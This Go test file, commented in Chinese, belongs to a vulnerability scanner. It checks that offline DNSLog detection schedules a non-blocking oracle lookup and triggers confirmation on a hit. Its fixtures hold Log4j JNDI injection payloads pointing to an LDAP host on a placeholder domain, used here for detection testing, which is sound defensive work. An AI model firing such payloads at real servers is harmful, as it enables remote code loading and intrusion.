package scanVuln

// dnslogOfflineOracle_test.go —— 离线"探针发出 5 秒后 oracle 反查"护栏（2026-11-03）
//
// 背景：内网（ConnectSuccess=false）时平台命中记录不会经 WS 广播到节点，只能查
// `v<首标签>.<根域>` 的 A 记录（10.10.10.2=平台见过）。此前批量检查每 100 个包才跑一次，
// 且 dnsLogScanOffline 在首轮无延时（快速 DNS 回调）时直接返回，导致内网 Log4j/SSRF
// 明明触发了 DNS 查询却永远报不出漏洞。
//
// 本文件钉住三件事：
//   1. 探针发出后不阻塞主流程（异步），但确实在等待窗口后发起 v 前缀反查；
//   2. oracle 命中会触发既有的 3 轮确认入口（由 confirmDnsLogOracleProbeFn 挂载点观测）；
//   3. 反查使用**探针域名首标签**，兼容 payload 带前缀的写法。

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	conf "github.com/TestSecScanClient/confType"
)

// TestDnsLogFirstLabel 首标签提取（oracle 只按首标签记 marker）
func TestDnsLogFirstLabel(t *testing.T) {
	cases := []struct{ in, want string }{
		{"abc123.d.test", "abc123"},
		{"ABC123.D.TEST.", "abc123"},
		{"foo.abc123.d.test", "foo"},
		{"", ""},
		{"   ", ""},
	}
	for _, c := range cases {
		if got := dnsLogFirstLabel(c.in); got != c.want {
			t.Errorf("dnsLogFirstLabel(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

// TestDnsLogOracleHitTriggersConfirm oracle 应答 10.10.10.2 时必须进入 3 轮确认入口
func TestDnsLogOracleHitTriggersConfirm(t *testing.T) {
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	marker := "oraclehit1"
	newDnsLogProbe(marker, "${jndi:ldap://a*.d.test/x}", "${jndi:ldap://a"+marker+".d.test/x}",
		"task-oracle-hit", "http://target/", "query", []string{"id"})

	oldWait := dnsLogOracleWait
	dnsLogOracleWait = 10 * time.Millisecond
	defer func() { dnsLogOracleWait = oldWait }()

	oldLookup := dnsLogLookupIPFn
	var mu sync.Mutex
	var queried []string
	dnsLogLookupIPFn = func(domain string) ([]string, error) {
		mu.Lock()
		queried = append(queried, domain)
		mu.Unlock()
		return []string{dnsLogOracleSeenIP}, nil
	}
	defer func() { dnsLogLookupIPFn = oldLookup }()

	got := make(chan *DnsLogProbeRecord, 1)
	oldConfirm := confirmDnsLogOracleProbeFn
	confirmDnsLogOracleProbeFn = func(rec *DnsLogProbeRecord) { got <- rec }
	defer func() { confirmDnsLogOracleProbeFn = oldConfirm }()

	dnsLogScheduleOracleCheck(marker, marker, "d.test")

	select {
	case rec := <-got:
		if rec == nil || rec.Marker != marker {
			t.Fatalf("确认入口收到的探测记录错误: %+v", rec)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("oracle 命中后未进入确认入口")
	}

	mu.Lock()
	defer mu.Unlock()
	if len(queried) == 0 {
		t.Fatal("应发起 oracle 反查")
	}
	if !strings.HasPrefix(queried[0], "v") || !strings.HasSuffix(queried[0], ".d.test") {
		t.Fatalf("oracle 查询应为 v{marker}.{root} 形态，实际 %q", queried[0])
	}
}

// TestDnsLogScanOfflineSchedulesOracleWithoutDelay 关键回归：
// 首轮请求没有延时（服务存在快速 DNS 回调漏洞）时，离线扫描也必须登记 5 秒反查，
// 且登记动作不能阻塞主扫描流程。
func TestDnsLogScanOfflineSchedulesOracleWithoutDelay(t *testing.T) {
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	defer setDnsLogTestConfig(t, conf.DnsLogPluginConfig{
		Platform:       "DNSLog",
		ConnectSuccess: false,
		DnslogRoot:     "d.test",
		Payloads:       []string{"${jndi:ldap://TestSecScan/x}"},
	})()

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("ok")) // 快速响应：延时判定必然不成立
	}))
	defer srv.Close()

	oldWait := dnsLogOracleWait
	dnsLogOracleWait = 2 * time.Second
	defer func() { dnsLogOracleWait = oldWait }()

	oldLookup := dnsLogLookupIPFn
	lookupCh := make(chan string, 4)
	dnsLogLookupIPFn = func(domain string) ([]string, error) {
		select {
		case lookupCh <- domain:
		default:
		}
		return []string{dnsLogOracleNotSeenIP}, nil // 未命中：不触发确认
	}
	defer func() { dnsLogLookupIPFn = oldLookup }()

	form := &conf.VulnFormYaml{
		VulnIde: "vuln-000008", Name: "DNSLog反连检测", Enabled: true, Level: "high",
	}
	hookRules := new(conf.HookRules)
	hookRules.Rules = make([]conf.HookList, 0)
	sc, err := NewScanner(ScannerOption{
		VulnForm:         form,
		Flow:             &conf.HttpCapturedFlow{URL: srv.URL + "/?id=1", Method: "GET"},
		TaskIde:          "task-offline-oracle",
		UUID:             "uuid-offline-oracle",
		Timeout:          10,
		HookRules:        hookRules,
		IgnoreCertErrors: true,
		AllowRedirects:   true,
		SilentReport:     true,
	})
	if err != nil {
		t.Fatalf("创建扫描器失败: %v", err)
	}
	defer sc.Close()

	start := time.Now()
	if _, found := sc.dnsLogScanOffline(); found {
		t.Fatal("没有延时、oracle 尚未反查时不应立即认定漏洞")
	}
	if elapsed := time.Since(start); elapsed > time.Second {
		t.Fatalf("离线扫描不应阻塞等待 oracle（耗时 %v）", elapsed)
	}

	select {
	case domain := <-lookupCh:
		if !strings.HasPrefix(domain, "v") || !strings.HasSuffix(domain, ".d.test") {
			t.Fatalf("oracle 查询应为 v{marker}.d.test 形态，实际 %q", domain)
		}
	case <-time.After(6 * time.Second):
		t.Fatal("探针发出后 5 秒窗口到期仍未发起 oracle 反查")
	}
}
